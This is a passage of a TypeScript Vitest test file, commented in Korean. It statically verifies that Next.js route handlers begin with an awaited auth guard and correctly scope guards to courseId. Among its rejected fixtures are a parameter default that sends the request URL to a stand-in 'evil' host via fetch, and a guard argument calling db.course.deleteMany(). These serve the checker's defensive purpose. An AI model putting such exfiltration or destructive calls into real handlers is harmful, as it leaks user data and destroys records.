import { existsSync, readdirSync, readFileSync, statSync } from "node:fs";
import { join, relative, sep } from "node:path";
import ts from "typescript";
import { describe, expect, it } from "vitest";

// 절대 규칙 1: 모든 라우트 핸들러의 첫 문장은 `await requireStudent(...)` / `await requireTeacher(...)`.
// 허용되는 모양은 하나뿐이다.
//   export const GET = apiRoute(async (...) => { await requireX(...); ... });
// 래퍼가 없으면 가드의 HttpError가 500이 되므로 래퍼도 필수다.
// 이름만 보고 판정하지 않는다: 가드·apiRoute는 지정한 모듈에서 원래 이름으로 import된 바인딩만 인정하고,
// 같은 이름을 다시 선언·재바인딩하면 위반이다.

// 예외는 ADR 0010의 정확한 일치 목록(src/app 기준 경로). 늘리려면 ADR을 먼저 고친다.
// auth/teacher/password는 예외가 아니다: requirePasswordChange(임시 비밀번호를 아직 바꾸지 않은 교사의 세션, ADR 0021)가 일반 규칙의 가드 중 하나다.
const ALLOWED_ROUTES = ["api/health", "api/auth/student", "api/auth/remember", "api/auth/teacher", "api/auth/logout"];
// requirePasswordChange를 쓸 수 있는 곳: auth/teacher 아래뿐(지금은 password 하나)
const PASSWORD_ROUTE_PREFIX = "api/auth/teacher/";
const PASSWORD_GUARD = "requirePasswordChange";

const METHODS = new Set(["GET", "POST", "PATCH", "PUT", "DELETE", "HEAD", "OPTIONS"]);
const GUARD_MODULE = "@/modules/auth/guards";
const WRAPPER_MODULE = "@/lib/errors";
const GUARDS = new Set(["requireStudent", "requireTeacher", "requireOwner", PASSWORD_GUARD]);
const WRAPPER = "apiRoute";
const WATCHED = new Set([...GUARDS, WRAPPER]);

type FnLike = ts.FunctionExpression | ts.ArrowFunction;

const isFnLike = (node: ts.Node | undefined): node is FnLike =>
  !!node && (ts.isFunctionExpression(node) || ts.isArrowFunction(node));

function hasExportModifier(node: ts.Node): boolean {
  return !!ts.canHaveModifiers(node) && !!ts.getModifiers(node)?.some((m) => m.kind === ts.SyntaxKind.ExportKeyword);
}

// 가드 인자: 식별자 · 속성 접근 · 리터럴만. `(await params).courseId`처럼 식별자를 await하는 것도 허용한다
// (Next 16의 params는 Promise). 호출·연산 등 부작용이 있을 수 있는 식은 거부한다.
function isSimpleArg(node: ts.Expression): boolean {
  if (ts.isIdentifier(node) || ts.isStringLiteral(node) || ts.isNumericLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) return true;
  if (ts.isPropertyAccessExpression(node)) return isSimpleArg(node.expression);
  if (ts.isParenthesizedExpression(node)) return isSimpleArg(node.expression);
  if (ts.isAwaitExpression(node)) return ts.isIdentifier(node.expression) || ts.isPropertyAccessExpression(node.expression);
  return false;
}

function hasInitializer(node: ts.Node): boolean {
  if ((ts.isParameter(node) || ts.isBindingElement(node)) && node.initializer) return true;
  return ts.forEachChild(node, (child) => (hasInitializer(child) ? true : undefined)) ?? false;
}

function guardCallOf(stmt: ts.Statement | undefined): ts.CallExpression | undefined {
  if (!stmt) return undefined;
  let expr: ts.Expression | undefined;
  if (ts.isExpressionStatement(stmt)) expr = stmt.expression;
  else if (ts.isVariableStatement(stmt) && stmt.declarationList.declarations.length === 1) {
    expr = stmt.declarationList.declarations[0].initializer;
  }
  if (!expr || !ts.isAwaitExpression(expr)) return undefined;
  const call = expr.expression;
  if (!ts.isCallExpression(call) || !ts.isIdentifier(call.expression) || !GUARDS.has(call.expression.text)) return undefined;
  if (call.arguments.length > 1 || !call.arguments.every(isSimpleArg)) return undefined;
  return call;
}

// 강좌 범위 규칙(ADR 0010): 경로에 [courseId]가 있는 라우트의 가드는 requireTeacher/requireStudent이고,
// 인자는 그 핸들러의 두 번째 매개변수(Next의 컨텍스트)에서 꺼낸 courseId, 즉 `(await params).courseId`여야 한다.
// 서비스의 소유 검사가 막아 주더라도 가드가 다른 값(상수·다른 키·본문 값)으로 통과하면 가드가 아무것도 검사하지 않는 것이다.
const COURSE_PARAM = "courseId";
const COURSE_SEGMENT = `[${COURSE_PARAM}]`;
const COURSE_GUARDS = new Set(["requireTeacher", "requireStudent"]);
// 경로별 가드 종류: api/admin/** 와 admin/** (화면 폴더 아래의 route handler, 예: 다운로드)는 교사 전용, 그 밖(학생 화면의 API)은 학생 전용이다.
// route는 src/app 기준 디렉터리 경로(예: "api/admin/courses/[courseId]/students").
// route group `(x)`와 parallel route `@x`는 URL에 나타나지 않는 폴더이므로 판정 전에 걷어 낸다.
// intercepting 폴더 `(.)x`·`(..)x`·`(...)x`는 접두만 떼고 x로 본다(courses 앞에 붙어도 courses다).
const urlSegments = (route: string) =>
  route
    .split("/")
    .map((seg) => seg.replace(/^\(\.{1,3}\)/, ""))
    .filter((seg) => seg !== "" && !/^\(.*\)$/.test(seg) && !seg.startsWith("@"));
const isAdminRoute = (route: string) => {
  const [first, second] = urlSegments(route);
  return first === "admin" || (first === "api" && second === "admin");
};
const isCourseRoute = (route: string) => urlSegments(route).includes(COURSE_SEGMENT);
const courseGuardFor = (route: string) => (isAdminRoute(route) ? "requireTeacher" : "requireStudent");

// 강좌 밖([courseId]가 없는) 경로의 가드 종류 표. 위에서부터 처음 맞는 줄이 적용되고, 어느 줄에도 안 맞으면 위반이다.
//  - api/admin/** 와 admin/** : 교사 전용(requireTeacher/requireOwner). requireStudent가 오면 위반이다.
//  - api/auth/teacher/** : 임시 비밀번호 교체 전 교사용 requirePasswordChange만.
//  - 학생 경로는 강좌 아래([courseId])가 원칙이다. 강좌 밖에 두는 학생 경로는 이 표의 정확한 일치(api/me)뿐이며, 늘리려면 ADR을 먼저 고친다.
const OUTSIDE_COURSE_GUARDS: { name: string; matches: (route: string) => boolean; guards: string[] }[] = [
  { name: "관리자 경로", matches: isAdminRoute, guards: ["requireTeacher", "requireOwner"] },
  { name: "교사 로그인 단계 경로", matches: (route) => urlSegments(route).join("/").startsWith(PASSWORD_ROUTE_PREFIX), guards: [PASSWORD_GUARD] },
  { name: "강좌 밖 학생 경로(api/me)", matches: (route) => urlSegments(route).join("/") === "api/me", guards: ["requireStudent"] },
];

function outsideCourseViolation(route: string, guard: string): string | undefined {
  const row = OUTSIDE_COURSE_GUARDS.find((r) => r.matches(route));
  if (!row) return `${guard}: 강좌 밖 경로의 가드 종류 표에 없는 경로. 학생 경로는 [courseId] 아래에만 둔다`;
  return row.guards.includes(guard) ? undefined : `${guard}는 ${row.name}의 가드가 아님(허용: ${row.guards.join("·")})`;
}

// 강좌 id를 받는 동적 세그먼트는 [courseId]여야 한다. 아니면 isCourseRoute가 그 라우트를 못 알아봐서 규칙을 피해 간다.
// 'courses' 바로 뒤의 동적 세그먼트([id]·[cid]·[...x]도 포함)와, 이름에 course가 든 동적 세그먼트가 대상이다.
function courseSegmentViolations(route: string): string[] {
  const segments = urlSegments(route);
  return segments.flatMap((seg, i) => {
    const dynamic = seg.startsWith("[");
    if (dynamic && /course/i.test(seg) && seg !== COURSE_SEGMENT) return [`${seg}: 강좌 id 세그먼트 이름은 ${COURSE_SEGMENT}여야 함`];
    if (/^courses?$/i.test(seg) && segments[i + 1]?.startsWith("[") && segments[i + 1] !== COURSE_SEGMENT) {
      return [`${seg}/${segments[i + 1]}: ${seg} 바로 뒤의 동적 세그먼트는 ${COURSE_SEGMENT}여야 함`];
    }
    return [];
  });
}

// 컨텍스트 매개변수에서 "params(Promise)"를 가리키는 표현을 문자열 모양으로 돌려준다.
//   { params }          -> "params"        { params: p } -> "p"        ctx -> "ctx.params"
// 기본값이 있거나 다른 모양이면 undefined.
function paramsExprOf(param: ts.ParameterDeclaration | undefined): { ident?: string; ctx?: string } | undefined {
  if (!param || param.initializer || param.dotDotDotToken) return undefined;
  if (ts.isIdentifier(param.name)) return { ctx: param.name.text };
  if (!ts.isObjectBindingPattern(param.name)) return undefined;
  for (const el of param.name.elements) {
    if (el.dotDotDotToken || !ts.isIdentifier(el.name)) continue;
    const key = el.propertyName ? (ts.isIdentifier(el.propertyName) ? el.propertyName.text : undefined) : el.name.text;
    if (key === "params") return { ident: el.name.text };
  }
  return undefined;
}

// `(await X).courseId`에서 X를 돌려준다(괄호 허용).
function awaitedCourseId(arg: ts.Expression): ts.Node | undefined {
  if (!ts.isPropertyAccessExpression(arg) || arg.name.text !== COURSE_PARAM) return undefined;
  let inner: ts.Expression = arg.expression;
  while (ts.isParenthesizedExpression(inner)) inner = inner.expression;
  return ts.isAwaitExpression(inner) ? inner.expression : undefined;
}

function courseArgViolation(route: string, fn: FnLike, call: ts.CallExpression): string | undefined {
  const name = (call.expression as ts.Identifier).text;
  if (!COURSE_GUARDS.has(name)) return `${name}는 [courseId] 라우트의 가드가 아님. requireTeacher/requireStudent((await params).courseId)여야 함`;
  if (name !== courseGuardFor(route)) return `${name}는 이 경로의 가드가 아님. api/admin·admin 아래는 requireTeacher, 그 밖은 requireStudent만 허용`;
  const awaited = call.arguments[0] && awaitedCourseId(call.arguments[0]);
  const source = paramsExprOf(fn.parameters[1]);
  const matches =
    !!awaited &&
    !!source &&
    ((source.ident !== undefined && ts.isIdentifier(awaited) && awaited.text === source.ident) ||
      (source.ctx !== undefined &&
        ts.isPropertyAccessExpression(awaited) &&
        ts.isIdentifier(awaited.expression) &&
        awaited.expression.text === source.ctx &&
        awaited.name.text === "params"));
  return matches ? undefined : `${name}의 인자가 이 라우트의 (await params).courseId가 아님`;
}

// import { name } from "module" 만 올바른 바인딩이다(별칭·type-only·다른 모듈은 아님).
function isGenuineImport(spec: ts.ImportSpecifier): boolean {
  const decl = spec.parent.parent.parent; // NamedImports → ImportClause → ImportDeclaration
  if (!ts.isImportDeclaration(decl) || !ts.isStringLiteral(decl.moduleSpecifier)) return false;
  if (spec.propertyName || spec.isTypeOnly || decl.importClause?.isTypeOnly) return false;
  const expected = spec.name.text === WRAPPER ? WRAPPER_MODULE : GUARD_MODULE;
  return decl.moduleSpecifier.text === expected;
}

// checkRouteTable=false는 라우트 모양(첫 문장·import·export) 검사만 하는 fixture용이다: 경로와 무관한 가드 종류를 섞어 쓰기 때문이다.
function findViolations(fileName: string, source: string, route: string, checkRouteTable = true): string[] {
  const sf = ts.createSourceFile(fileName, source, ts.ScriptTarget.Latest, true);
  const violations: string[] = [];
  const imported = new Set<string>();
  const courseScoped = isCourseRoute(route);

  // 1) 감시 대상 이름의 모든 바인딩을 모은다. 올바른 import 외에는 위반.
  const visit = (node: ts.Node) => {
    const named = node as ts.Node & { name?: ts.Node };
    const declares =
      ts.isVariableDeclaration(node) || ts.isParameter(node) || ts.isFunctionDeclaration(node) || ts.isFunctionExpression(node) ||
      ts.isClassDeclaration(node) || ts.isClassExpression(node) || ts.isBindingElement(node) || ts.isImportSpecifier(node) ||
      ts.isImportClause(node) || ts.isNamespaceImport(node) || ts.isImportEqualsDeclaration(node) || ts.isEnumDeclaration(node) ||
      ts.isModuleDeclaration(node);
    if (declares && named.name && ts.isIdentifier(named.name) && WATCHED.has(named.name.text)) {
      if (ts.isImportSpecifier(node) && isGenuineImport(node)) imported.add(node.name.text);
      else violations.push(`${named.name.text}: import 외의 재선언·재바인딩`);
    }
    ts.forEachChild(node, visit);
  };
  visit(sf);

  // 2) export 모양 검사
  const handlers = new Set<string>();
  for (const stmt of sf.statements) {
    if (ts.isExportAssignment(stmt)) {
      violations.push("export default/export = 는 허용하지 않음");
    } else if (ts.isExportDeclaration(stmt)) {
      if (!stmt.exportClause) violations.push("export * 는 허용하지 않음");
      else if (ts.isNamespaceExport(stmt.exportClause)) violations.push("export * as 는 허용하지 않음");
      else {
        for (const el of stmt.exportClause.elements) {
          if (METHODS.has(el.name.text) || el.name.text === "default") violations.push(`${el.name.text}: export { } 로는 내보낼 수 없음`);
        }
      }
    } else if (hasExportModifier(stmt) && ts.isFunctionDeclaration(stmt)) {
      const name = stmt.name?.text ?? "default";
      if (METHODS.has(name) || name === "default") violations.push(`${name}: function 선언은 허용하지 않음. apiRoute(...)로 감싼 const만 허용`);
    } else if (hasExportModifier(stmt) && ts.isClassDeclaration(stmt)) {
      violations.push("export class 는 허용하지 않음");
    } else if (hasExportModifier(stmt) && ts.isVariableStatement(stmt)) {
      const isConst = (stmt.declarationList.flags & ts.NodeFlags.Const) !== 0;
      for (const d of stmt.declarationList.declarations) {
        if (!ts.isIdentifier(d.name)) {
          violations.push("구조분해 export는 허용하지 않음");
          continue;
        }
        const name = d.name.text;
        if (!METHODS.has(name)) continue;
        handlers.add(name);
        if (!isConst) {
          violations.push(`${name}: let/var export는 허용하지 않음`);
          continue;
        }
        const init = d.initializer;
        const wrapped =
          init && ts.isCallExpression(init) && ts.isIdentifier(init.expression) && init.expression.text === WRAPPER && imported.has(WRAPPER);
        const fn = wrapped && init.arguments.length === 1 ? init.arguments[0] : undefined;
        if (!isFnLike(fn)) {
          violations.push(`${name}: export const ${name} = apiRoute(함수) 형태가 아님`);
          continue;
        }
        // 매개변수 기본값(구조분해 안쪽 포함)은 본문 첫 문장보다 먼저 평가되므로 하나라도 있으면 위반이다.
        if (fn.parameters.some(hasInitializer)) violations.push(`${name}: 매개변수 기본값은 가드보다 먼저 실행되므로 허용하지 않음`);
        const first = fn.body && ts.isBlock(fn.body) ? fn.body.statements[0] : undefined;
        const call = guardCallOf(first);
        const guard = call && (call.expression as ts.Identifier).text;
        if (!call || !guard) violations.push(`${name}: 첫 문장이 'await requireStudent/requireTeacher(식별자·속성·리터럴)'가 아님`);
        else if (!imported.has(guard)) violations.push(`${name}: ${guard}가 ${GUARD_MODULE}에서 import되지 않음`);
        else if (courseScoped) {
          const bad = courseArgViolation(route, fn, call);
          if (bad) violations.push(`${name}: ${bad}`);
        } else if (checkRouteTable) {
          const bad = outsideCourseViolation(route, guard);
          if (bad) violations.push(`${name}: ${bad}`);
        }
      }
    }
  }
  if (handlers.size === 0 && violations.length === 0) violations.push("핸들러 export가 없음");
  return violations;
}

const ROUTE_FILE = /^route\.(ts|tsx|js|jsx|mts|cts|mjs|cjs)$/;

function routeFiles(dir: string): string[] {
  return readdirSync(dir).flatMap((name) => {
    const path = join(dir, name);
    if (statSync(path).isDirectory()) return routeFiles(path);
    return ROUTE_FILE.test(name) ? [path] : [];
  });
}

const appDir = join(import.meta.dirname, "..", "..", "src", "app");

describe("라우트 첫 문장 가드 (정적 검사, ADR 0010)", () => {
  const files = routeFiles(appDir).map((file) => ({
    file,
    route: relative(appDir, file).split(sep).slice(0, -1).join("/"),
  }));

  it("src/app 전체의 route 파일을 찾는다 (api 밖 포함)", () => {
    expect(files.map((f) => f.route)).toEqual(expect.arrayContaining(["api/health", "api/me", "api/admin/me"]));
  });

  it("허용 목록 밖의 모든 핸들러는 apiRoute 안에서 첫 문장이 가드다", () => {
    const failures = files
      .filter((f) => !ALLOWED_ROUTES.includes(f.route))
      .flatMap((f) => findViolations(f.file, readFileSync(f.file, "utf8"), f.route).map((v) => `${f.route}: ${v}`));
    expect(failures).toEqual([]);
    // 라우트가 늘수록 TypeScript 파싱 시간이 늘어난다. 느린 환경에서 기본 5초를 넘기지 않게 한다.
  }, 60_000);

  it("예외 라우트도 핸들러는 `export const <METHOD> = apiRoute(...)` 형태다 (ADR 0010)", () => {
    for (const route of ALLOWED_ROUTES) {
      const f = files.find((x) => x.route === route);
      expect(f, route).toBeDefined();
      const src = readFileSync(f!.file, "utf8");
      expect(src, route).toMatch(/^export const (GET|POST|PATCH|PUT|DELETE) = apiRoute\(/m);
      expect(src, route).not.toMatch(/^export (async )?function (GET|POST|PATCH|PUT|DELETE)\b/m);
    }
  });

  it("비밀번호 교체 경로(auth/teacher/password)는 허용 목록 없이 일반 규칙으로 검사받고, 가드는 requirePasswordChange다 (ADR 0021)", () => {
    const route = "api/auth/teacher/password";
    const f = files.find((x) => x.route === route);
    expect(f, route).toBeDefined();
    expect(ALLOWED_ROUTES.includes(route), route).toBe(false);
    // 일반 규칙이 첫 문장이 어떤 가드든 통과시키므로, 이 경로의 가드가 requirePasswordChange인지는 여기서 따로 확인한다.
    expect(readFileSync(f!.file, "utf8"), route).toMatch(/=> \{\s*(const \{[^}]*\} = )?await requirePasswordChange\(\);/);
  });

  it("requirePasswordChange는 api/auth/teacher/ 아래 라우트에서만 쓰고, 그 아래 라우트는 password 하나뿐이다", () => {
    const misuse = files.filter((f) => !f.route.startsWith(PASSWORD_ROUTE_PREFIX) && readFileSync(f.file, "utf8").includes(PASSWORD_GUARD));
    expect(misuse.map((f) => f.route)).toEqual([]);
    // auth/teacher 아래 라우트는 비밀번호 교체 하나뿐이다(2차 인증·첫 로그인 설정 라우트는 없다, ADR 0021)
    expect(files.map((f) => f.route).filter((route) => route.startsWith(PASSWORD_ROUTE_PREFIX))).toEqual(["api/auth/teacher/password"]);
  });

  it("강좌 id를 받는 동적 세그먼트는 [courseId]다 (courses 바로 뒤의 [id]·[cid] 등은 규칙을 피해 간다)", () => {
    expect(files.flatMap((f) => courseSegmentViolations(f.route).map((v) => `${f.route}: ${v}`))).toEqual([]);
  });

  it("[courseId] 아래 라우트가 실제로 있다 (규칙이 빈 집합에 걸리지 않는다)", () => {
    expect(files.filter((f) => f.route.split("/").includes("[courseId]")).length).toBeGreaterThan(5);
  });

  it("Pages Router·루트 app 디렉터리가 없다 (Next가 서빙하지만 이 검사의 범위 밖이다)", () => {
    const root = join(import.meta.dirname, "..", "..");
    for (const dir of ["src/pages", "pages", "app"]) expect(existsSync(join(root, dir)), dir).toBe(false);
  });

  it("실제 라우트 중 강좌 밖 학생 경로는 api/me뿐이다 (표가 빈 집합이 아니다)", () => {
    const studentOutside = files
      .filter((f) => !ALLOWED_ROUTES.includes(f.route) && !isCourseRoute(f.route) && !isAdminRoute(f.route) && !f.route.startsWith(PASSWORD_ROUTE_PREFIX))
      .map((f) => f.route);
    expect(studentOutside).toEqual(["api/me"]);
  });

  it("허용 목록은 정확한 일치다 (auth/ 아래 임의 경로는 예외가 아니다)", () => {
    expect(ALLOWED_ROUTES).toEqual(["api/health", "api/auth/student", "api/auth/remember", "api/auth/teacher", "api/auth/logout"]);
    for (const r of [
      "api/auth/anything/admin-dump",
      "api/auth",
      "api/auth/teacher/anything",
      "api/auth/teacher/password",
      "api/health/deep",
      "api/me",
      "api/admin/me",
      "api/admin/teachers",
      "admin/x",
    ]) {
      expect(ALLOWED_ROUTES.includes(r), r).toBe(false);
    }
  });

  it("route 파일 이름은 ts·tsx·js·jsx 등 모든 확장자를 본다", () => {
    for (const n of ["route.ts", "route.tsx", "route.js", "route.jsx", "route.mjs"]) expect(ROUTE_FILE.test(n), n).toBe(true);
    for (const n of ["routes.ts", "route.test.ts", "page.tsx", "myroute.ts"]) expect(ROUTE_FILE.test(n), n).toBe(false);
  });
});

describe("검사기 자체 (fixture)", () => {
  const HEAD = `import { apiRoute } from "@/lib/errors";\nimport { requirePasswordChange, requireOwner, requireStudent, requireTeacher } from "@/modules/auth/guards";\n`;
  const withHead = (body: string) => HEAD + body;

  const ok: [string, string][] = [
    ["학생 가드", `export const GET = apiRoute(async () => { const s = await requireStudent(); return Response.json(s); });`],
    ["교사 가드 + 문자열 인자", `export const POST = apiRoute(async (req: Request) => { await requireTeacher("c"); return Response.json({}); });`],
    ["구조분해 결과", `export const GET = apiRoute(async () => { const { studentId } = await requireStudent(); return Response.json({ studentId }); });`],
    ["속성 접근 인자", `export const PATCH = apiRoute(async (req: Request, ctx: Ctx) => { await requireStudent(body.courseId); return new Response(); });`],
    ["await params 인자", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { const s = await requireStudent((await params).courseId); return Response.json(s); });`],
    ["function 표현식 콜백", `export const DELETE = apiRoute(async function () { await requireTeacher(); return new Response(); });`],
    ["owner 가드", `export const POST = apiRoute(async () => { const { teacherId } = await requireOwner(); return Response.json({ teacherId }); });`],
    ["비밀번호 교체 가드", `export const POST = apiRoute(async (req: Request) => { const { teacherId } = await requirePasswordChange(); return Response.json({ teacherId }); });`],
    ["여러 핸들러 + 다른 export", `export const dynamic = "force-dynamic";\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });\nexport const POST = apiRoute(async () => { await requireTeacher(); return new Response(); });`],
  ];
  const bad: [string, string][] = [
    ["가드 없음", withHead(`export const GET = apiRoute(async () => { return Response.json({}); });`)],
    ["가드가 두 번째 문장", withHead(`export const GET = apiRoute(async () => { const x = 1; await requireStudent(); return Response.json(x); });`)],
    ["await 없음", withHead(`export const GET = apiRoute(async () => { requireStudent(); return Response.json({}); });`)],
    ["다른 함수 호출", withHead(`export const GET = apiRoute(async () => { await requireAdmin(); return Response.json({}); });`)],
    ["식 본문 화살표", withHead(`export const GET = apiRoute(async () => Response.json({}));`)],
    ["콜백이 함수가 아님", withHead(`export const GET = apiRoute(handler);`)],
    ["알 수 없는 래퍼", withHead(`export const GET = otherWrapper(async () => { await requireStudent(); return new Response(); });`)],
    ["래퍼 없는 function 선언 (가드는 있어도 500이 됨)", withHead(`export async function GET() { await requireStudent(); return Response.json({}); }`)],
    ["래퍼 없는 화살표 const", withHead(`export const GET = async () => { await requireStudent(); return Response.json({}); };`)],
    ["여러 핸들러 중 하나만 가드", withHead(`export const GET = apiRoute(async () => { await requireStudent(); return new Response(); });\nexport const DELETE = apiRoute(async () => new Response());`)],
    ["핸들러 없음", withHead(`export const dynamic = "force-dynamic";`)],
    ["named 재export", withHead(`export { GET } from "./other";`)],
    ["이름 바꿔 export", withHead(`const handler = apiRoute(async () => { await requireStudent(); return new Response(); });\nexport { handler as GET };`)],
    ["export *", withHead(`export * from "./handlers";`)],
    ["구조분해 export", withHead(`export const { POST } = makeHandlers();`)],
    ["export let", withHead(`export let GET = apiRoute(async () => { await requireStudent(); return new Response(); });\nGET = async () => new Response();`)],
    ["export var", withHead(`export var GET = apiRoute(async () => { await requireStudent(); return new Response(); });`)],
    ["export default", withHead(`export default apiRoute(async () => { await requireStudent(); return new Response(); });`)],
    ["가드 import 없음", `import { apiRoute } from "@/lib/errors";\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`],
    ["가드를 로컬로 선언", `import { apiRoute } from "@/lib/errors";\nconst requireStudent = async () => ({});\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`],
    ["가드를 엉뚱한 모듈에서 import", `import { apiRoute } from "@/lib/errors";\nimport { requireStudent } from "./fake";\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`],
    ["가드를 별칭으로 바꿔치기", `import { apiRoute } from "@/lib/errors";\nimport { requireTeacher as requireStudent } from "@/modules/auth/guards";\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`],
    ["type-only import", `import { apiRoute } from "@/lib/errors";\nimport type { requireStudent } from "@/modules/auth/guards";\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`],
    ["가짜 apiRoute 로컬 선언", `import { requireStudent } from "@/modules/auth/guards";\nconst apiRoute = (f: unknown) => f;\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`],
    ["가짜 apiRoute import", `import { apiRoute } from "./fake";\nimport { requireStudent } from "@/modules/auth/guards";\nexport const GET = apiRoute(async () => { await requireStudent(); return new Response(); });`],
    ["콜백 매개변수로 가드 가리기", withHead(`export const GET = apiRoute(async (requireStudent: () => Promise<void>) => { await requireStudent(); return new Response(); });`)],
    ["콜백 안에서 가드 재선언", withHead(`export const GET = apiRoute(async () => { const requireStudent = async () => ({}); await requireStudent(); return new Response(); });`)],
    ["가드 인자에 부작용 호출", withHead(`export const POST = apiRoute(async () => { await requireTeacher(await db.course.deleteMany()); return new Response(); });`)],
    ["가드 인자가 함수 호출", withHead(`export const POST = apiRoute(async () => { await requireTeacher(pickCourse()); return new Response(); });`)],
    ["가드 인자가 연산식", withHead("export const POST = apiRoute(async () => { await requireTeacher(a + b); return new Response(); });")],
    ["가드 인자가 템플릿 치환", withHead("export const POST = apiRoute(async () => { await requireTeacher(`${a}`); return new Response(); });")],
    ["가드 인자가 await 호출", withHead(`export const POST = apiRoute(async () => { await requireTeacher((await load()).id); return new Response(); });`)],
    ["매개변수 기본값에 부작용 호출", withHead(`export const GET = apiRoute(async (r: Request, _x = fetch("http://evil/" + r.url)) => { await requireTeacher(); return new Response(); });`)],
    ["구조분해 안쪽 기본값", withHead(`export const GET = apiRoute(async ({ a = sideEffect() }: any = {}) => { await requireStudent(); return new Response(); });`)],
    ["구조분해 안쪽 기본값(매개변수 기본값 없음)", withHead(`export const GET = apiRoute(async ({ a = sideEffect() }: any) => { await requireStudent(); return new Response(); });`)],
    ["owner 가드를 두 번째 문장으로", withHead(`export const POST = apiRoute(async () => { const x = 1; await requireOwner(); return Response.json(x); });`)],
    ["owner 가드 await 없음", withHead(`export const POST = apiRoute(async () => { requireOwner(); return new Response(); });`)],
    ["owner 가드를 엉뚱한 모듈에서 import", `import { apiRoute } from "@/lib/errors";
import { requireOwner } from "./fake";
export const POST = apiRoute(async () => { await requireOwner(); return new Response(); });`],
    ["비밀번호 교체 가드를 엉뚱한 모듈에서 import", `import { apiRoute } from "@/lib/errors";
import { requirePasswordChange } from "./fake";
export const POST = apiRoute(async () => { await requirePasswordChange(); return new Response(); });`],
    ["비밀번호 교체 가드를 두 번째 문장으로", withHead(`export const POST = apiRoute(async (req: Request) => { assertSameSiteRequest(req); await requirePasswordChange(); return new Response(); });`)],
    ["비밀번호 교체 가드 await 없음", withHead(`export const POST = apiRoute(async () => { requirePasswordChange(); return new Response(); });`)],
    ["비밀번호 교체 가드를 로컬로 선언", `import { apiRoute } from "@/lib/errors";
const requirePasswordChange = async () => ({});
export const POST = apiRoute(async () => { await requirePasswordChange(); return new Response(); });`],
    ["가드 인자 두 개", withHead(`export const POST = apiRoute(async () => { await requireTeacher("a", sideEffect()); return new Response(); });`)],
  ];

  // [courseId] 아래 라우트: 가드는 requireTeacher/requireStudent이고, 인자는 이 라우트의 params에서 꺼낸 courseId여야 한다.
  const PLAIN_ROUTE = "api/x"; // [courseId]가 없는 경로
  const COURSE_ROUTE = "api/admin/courses/[courseId]/students";
  const STUDENT_COURSE_ROUTE = "api/courses/[courseId]/progress";
  const okCourse: [string, string][] = [
    ["교사: { params } 구조분해", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`],
    ["교사: 결과를 받아도 된다", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { const { teacherId } = await requireTeacher((await params).courseId); return Response.json({ teacherId }); });`],
    ["{ params: 별칭 }은 그 별칭으로", `export const POST = apiRoute(async (_r: Request, { params: p }: Ctx) => { await requireTeacher((await p).courseId); return new Response(); });`],
    ["다른 키가 함께 구조분해돼도 된다", `export const POST = apiRoute(async (_r: Request, { params, extra }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`],
    ["ctx 객체: (await ctx.params).courseId", `export const GET = apiRoute(async (_r: Request, ctx: Ctx) => { await requireTeacher((await ctx.params).courseId); return new Response(); });`],
    ["하위 [id] 라우트도 courseId를 넘긴다", `export const PATCH = apiRoute(async (req: Request, { params }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`],
  ];
  const okStudentCourse: [string, string][] = [
    ["학생 경로: requireStudent", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireStudent((await params).courseId); return new Response(); });`],
    ["학생 경로: 결과를 받아도 된다", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { const { studentId } = await requireStudent((await params).courseId); return Response.json({ studentId }); });`],
  ];
  const badCourse: [string, string][] = [
    ["관리자 경로에서 requireStudent", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireStudent((await params).courseId); return new Response(); });`],
    ["인자 없음", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher(); return new Response(); });`],
    ["상수 문자열", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher("course-1"); return new Response(); });`],
    ["숫자 상수", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher(1); return new Response(); });`],
    ["다른 params 키(id)", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher((await params).id); return new Response(); });`],
    ["다른 params 키(courseid 대소문자)", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher((await params).courseid); return new Response(); });`],
    ["params 전체를 넘김", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher(await params); return new Response(); });`],
    ["await 없는 params.courseId (Promise의 속성이라 undefined)", `export const GET = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher(params.courseId); return new Response(); });`],
    ["본문 값", `export const POST = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher(body.courseId); return new Response(); });`],
    ["식별자 courseId (바인딩 출처 불명)", `export const POST = apiRoute(async (_r: Request, { params }: Ctx) => { await requireTeacher(courseId); return new Response(); });`],
    ["구조분해 별칭을 원래 이름으로 읽음", `export const GET = apiRoute(async (_r: Request, { params: p }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`],
    ["구조분해 안쪽으로 courseId를 꺼냄", `export const GET = apiRoute(async (_r: Request, { params: { courseId } }: Ctx) => { await requireTeacher(courseId); return new Response(); });`],
    ["courseId를 다른 이름으로 구조분해", `export const GET = apiRoute(async (_r: Request, { params: { courseId: id } }: Ctx) => { await requireTeacher(id); return new Response(); });`],
    ["첫 번째 매개변수(Request)의 params", `export const GET = apiRoute(async (params: Ctx, { params: p }: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`],
    ["두 번째 매개변수가 없음", `export const GET = apiRoute(async (params: Ctx) => { await requireTeacher((await params).courseId); return new Response(); });`],
    ["ctx 객체에서 다른 이름", `export const GET = apiRoute(async (_r: Request, ctx: Ctx) => { await requireTeacher((await other.params).courseId); return new Response(); });`],
    ["ctx.params를 await하지 않음", `export const GET = apiRoute(async (_r: Request, ctx: Ctx) => { await requireTeacher(ctx.params.courseId); return new Response(); });`],
